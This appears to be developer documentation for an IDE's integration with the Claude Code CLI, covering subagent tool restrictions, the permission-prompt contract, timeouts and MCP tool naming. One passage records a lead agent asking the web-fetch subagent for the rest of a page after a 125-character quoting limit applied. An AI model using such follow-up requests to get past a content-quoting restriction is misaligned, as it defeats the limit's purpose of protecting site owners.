`real-research-tools-prompt-calls.jsonl`; `record.test.ts` checks them.

| Call | `web-researcher` | `fact-checker` | `general-purpose` |
| --- | --- | --- | --- |
| Bash | No such tool available | No such tool available | ran |
| `mcp__oide__vault_list` | No such tool available | No such tool available | reached the permission prompt |
| `mcp__oide__web_capture` | ran | ran | ran |
| Read of a project file | No such tool available | ran | ran |

- **A `tools` list in `--agents` keeps built-in and MCP tools out**, though the session has them: the CLI answers `No such tool available`, and nothing reaches the
  prompt tool or the MCP server. `ToolSearch` with `select:` does not load them either; it returned `web_capture` only.
- The main conversation's `init.tools` had no WebFetch in this session, but WebFetch in the `tools` list still gave both subagents the tool (their own lists name it).

## Reading a page without WebFetch

Since 2.1.287 a session signed in with a claude.ai account may read pages through a built-in `web-fetch` subagent; the
main conversation then has no WebFetch, while other subagents keep it. It is off through an LLM gateway (since 2.1.330),
on Amazon Bedrock and with `DISABLE_TELEMETRY`
([Claude Code's documentation](https://code.claude.com/docs/en/tools-reference#web-fetch-subagent)).

Recorded 2026-12-31 from the real CLI **2.1.358** on Linux (`--model haiku`, init model `claude-haiku-5-5`) by
`node tools/fake-claude/record.mjs --out <dir> --research web-fetch`, launched like the recording above. The person asks
the lead to call WebFetch itself, then to use the subagent. Fixtures: `real-research-web-fetch.jsonl` and
`real-research-web-fetch-prompt-calls.jsonl` in `tools/fake-claude/fixtures/`.

1. **`init` shows it.** `tools` has `WebSearch` and no `WebFetch`; `agents` has `web-fetch` beside the built-in ones and
   oIDE's three. No setting or flag of ours caused it.
2. **The lead's own call fails without an ask.** The tool_result is an error: `No such tool available: WebFetch. WebFetch
   is not available directly in this context — use the Agent tool with subagent_type: "web-fetch" to read web pages
   instead.` (`tool_result_meta` `call_ended: "target_unavailable"`). The prompt tool never sees it.
3. **The subagent's WebFetch asks like any other.** `Agent {subagent_type: "web-fetch"}` runs in the foreground; its
   WebFetch reaches `mcp__oide__permission_prompt` with its own `tool_use_id`, whose `assistant` line has the Agent call
   as `parent_tool_use_id`. After the allow it reads the page and reports; the report is the Agent call's tool_result.

Seen the same day in two runs of a real research agent (oIDE's supervisor and MCP server, `opus`, Auto and Edit
automatically; not kept as fixtures), asked to read one named page itself: the lead started `web-fetch` at once, with no
failed call and no prompt, and got the page's content. The subagent quotes at most 125 characters at a time from a site
that is not pre-approved: in one run the lead asked it for the rest with SendMessage, in the other it reported one
sentence word for word and the rest in other words.

What a research agent is told about it: [research](research.md#reading-a-page-with-and-without-webfetch).

## Permission prompt tool contract

The CLI calls the MCP tool named in `--permission-prompt-tool` (oIDE: `mcp__oide__permission_prompt`):

```json
arguments: {"tool_name":"Bash","input":{"command":"mkdir deny-me-dir","description":"…"},"tool_use_id":"toolu_01VB…"}
_meta:     {"progressToken":2,"claudecode/toolUseId":"toolu_01VB…"}
```

and expects a text content holding one of:

```json
{"behavior":"allow","updatedInput":{…the (possibly edited) input…}}
{"behavior":"deny","message":"Denied by test server"}
```

- `AskUserQuestion` (the agent asking the user multiple-choice questions, often in plan mode) also reaches
  the prompt. Its answer is not Allow/Deny: the allow must carry `updatedInput: {questions, answers}`,
  `answers` keyed by the exact question text (a multi-select's labels joined with ", ", or the user's own
  "Other" text). An allow without `answers` makes the CLI tell the model "The user did not answer the
  questions." (`answeredQuestionInput` in `packages/protocol/src/agent.ts`.)
- A deny becomes the tool_result `{"is_error":true,"content":"<message>"}` with
  `tool_result_meta.permission_decision {decision:"reject",source:"user_reject"}`.
- MCP tools themselves (including `mcp__oide__submit_for_review`) also go through the prompt unless
  allowed, so `buildLaunch` pre-allows the oIDE read-only tools.
- Read-only commands (`echo …`) and `Read` are auto-allowed by the CLI and never reach the prompt.
- The prompt tool is hidden from the model's tool list; MCP tools are deferred and loaded by the model
  through `ToolSearch` (`select:mcp__oide__submit_for_review`), so the system prompt names the tool exactly.
- Prompts from subagents carry the **subagent's** tool_use id; oIDE maps it to the subagent through the
  `parent_tool_use_id` of the matching `tool-use` event.

**How long the CLI waits for an answer** (measured 2026-12-22, CLI 2.1.354, Windows 11, `--model haiku`, with
`node tools/fake-claude/record.mjs --out <dir> --unanswered`: an HTTP server like oIDE's leaves the call open and sends
nothing). `prompt` is the permission prompt tool; `tool` is a pre-allowed MCP tool whose own call stays open, as
`agents_start` and `oide_invoke` do while oIDE asks.

| Server entry in `--mcp-config` | The CLI waited | How oIDE sees it end | The tool_result (`is_error: true`) |
| --- | --- | --- | --- |
| no `timeout` | **60 s** (60,005 ms, both) | the connection closes; no `notifications/cancelled` | `prompt`: `<tool_use_error>Error calling tool (Bash): The operation timed out.</tool_use_error>`, no `tool_result_meta`, not in `permission_denials`. `tool`: `The operation timed out.`, `mcp_error_source: "downstream_unreachable"` |
| `"timeout": 100000000` | **more than 30 minutes**: still waiting at 31 min (`--hold 31 --server-timeout 100000000`), when the recording answered | it does not end; the late answer is taken as usual | the answer (the deny message; `tool` got its result) |

- So until 2026-12-22 every Claude Code agent's prompt died after a minute without an answer. The model read
  "timed out", which is what the orchestrator repeated. oIDE itself sets no limit.
- The limits are documented ([env-vars](https://code.claude.com/docs/en/env-vars), [mcp](https://code.claude.com/docs/en/mcp)):
  an HTTP server's request ends after 60 s by default, and a call with no response or progress after 5 minutes. The
  server entry's `timeout` (ms) raises both; `MCP_TOOL_TIMEOUT` does it for every server. The docs do not say how long
  a permission prompt waits, nor name `timeout` for `--mcp-config` files: the second row is what shows it works there.
- **oIDE passes `timeout: 100000000`** (about 28 hours, the CLI's own documented default for a whole tool call) on its
  `oide` entry only (`CLI_CALL_TIMEOUT_MS`, `packages/mcp-server/src/server.ts`). Other servers keep the CLI's limits.
- A call the CLI does drop withdraws the prompt with `permission-resolved.reason: 'expired'`
  ([mcp-server.md](mcp-server.md)); Focus and the orchestrator's panel say so in one line. A CLI that dies while it asks
  closes the connection the same way, so its prompt reads as expired too, next to the exit notice.

## MCP tool names (verified 2026-11-24, CLI 2.1.325)

One real `claude -p --model haiku` run with a stdio MCP server `probe` that lists the tools `db.schema`,
`plain_tool` and `with space+plus` gave, in the `init` event's `tools`:

```
mcp__probe__db_schema  mcp__probe__plain_tool  mcp__probe__with_space_plus
```

- Every character outside `[A-Za-z0-9_-]` in a tool name becomes `_` (`.`, space and `+` each map to
  one `_`). The model loaded it with `ToolSearch select:mcp__probe__db_schema` and called it by that name.
- `--allowedTools mcp__probe__db_schema` pre-allowed the call (no permission prompt, no denial), so
  allow and deny rules must use the normalized name.
- `resolveAgentMcpConfig` / `mcpToolName` (extension-host) already normalize this way, and since this
  check `buildLaunch` normalizes `ExtensionToolRef` server and tool names the same way.
- Server names were not tested with special characters: manifests and custom servers only allow `[A-Za-z0-9_-]`.

## Tools loaded from the start (`alwaysLoad`)

Measured 2026-12-25, CLI 2.1.354, Windows 11. `"alwaysLoad": true` on a server in the `--mcp-config` file keeps its tools
out of tool search ([documented](https://code.claude.com/docs/en/mcp#exempt-a-server-from-deferral) for every server type).
oIDE sets it on `spannercg` only.

- **By hand, `claude -p --model sonnet`**, one run each with the same spannercg server and a prompt that names
  `spannercg_explore`: without the option the first call was `ToolSearch select:mcp__spannercg__…`; with it, the first call
  was `spannercg_explore`. The first request was 38,036 tokens without and 38,894 with: about 860 more for two tools.
- **Agents started by oIDE** (`e2e/spannercg-worktree-real.spec.ts`, sonnet, both worktree cases): the `mcp.json` entry had
  `alwaysLoad: true`, and the calls were `spannercg_explore`, `Read`, `Edit`, with no `ToolSearch`. The spec now checks that.
  Its goal names the tool, so this shows that the tool is there, not that agents choose it more often.
- The `init` event lists the tools the same way with and without the option, so it does not show which are deferred.
- A server that never answers holds up the start for 30 s, with or without the option (one run each).

## Windows `.cmd` shims and multi-line arguments

`cmd.exe` ends the command line at a newline, so a multi-line `--append-system-prompt` passed through
`cmd.exe /d /s /c` silently drops every later flag (`--allowedTools`, extra flags). `resolveSpawn` now
detects a newline in any argument for a `.cmd`/`.bat` target, reads the shim, and when it is an
npm-style shim (`"%dp0%\node_modules\…\cli.js"`, or `"%~dp0x.mjs"` like fake-claude's) runs that script
with Node directly (`node` from PATH inside Electron). Other shims get newlines replaced by spaces.
`claude.exe` (the native installer) is spawned directly and is not affected.

## Fallbacks

| Feature | Primary | Fallback |
| --- | --- | --- |
| Mode change (Focus mode menu, Shift+Tab) | `set_permission_mode` control request | interrupt + dispose, respawn with `--resume` and the new mode |
| Stop / Pause | `interrupt` control request | SIGINT (on Windows this terminates the process); `dispose` then kills the tree (`taskkill /T /F`) |
| Stop one background command ([ADR 0054](../../adr/0054-stopping-an-agent-s-background-commands.md)) | `stop_task` control request | none: an `error` answer is shown as is |
| Auto mode | `--permission-mode auto` | `default` plus oIDE allow rules, when help lacks `auto` |
| Effort | `--effort` | hidden when help lacks it |
| `.cmd` shim on Windows | spawn without a shell | `cmd.exe /d /s /c` with cross-spawn style escaping (tested with `& | % ^ " ( ) !`) |
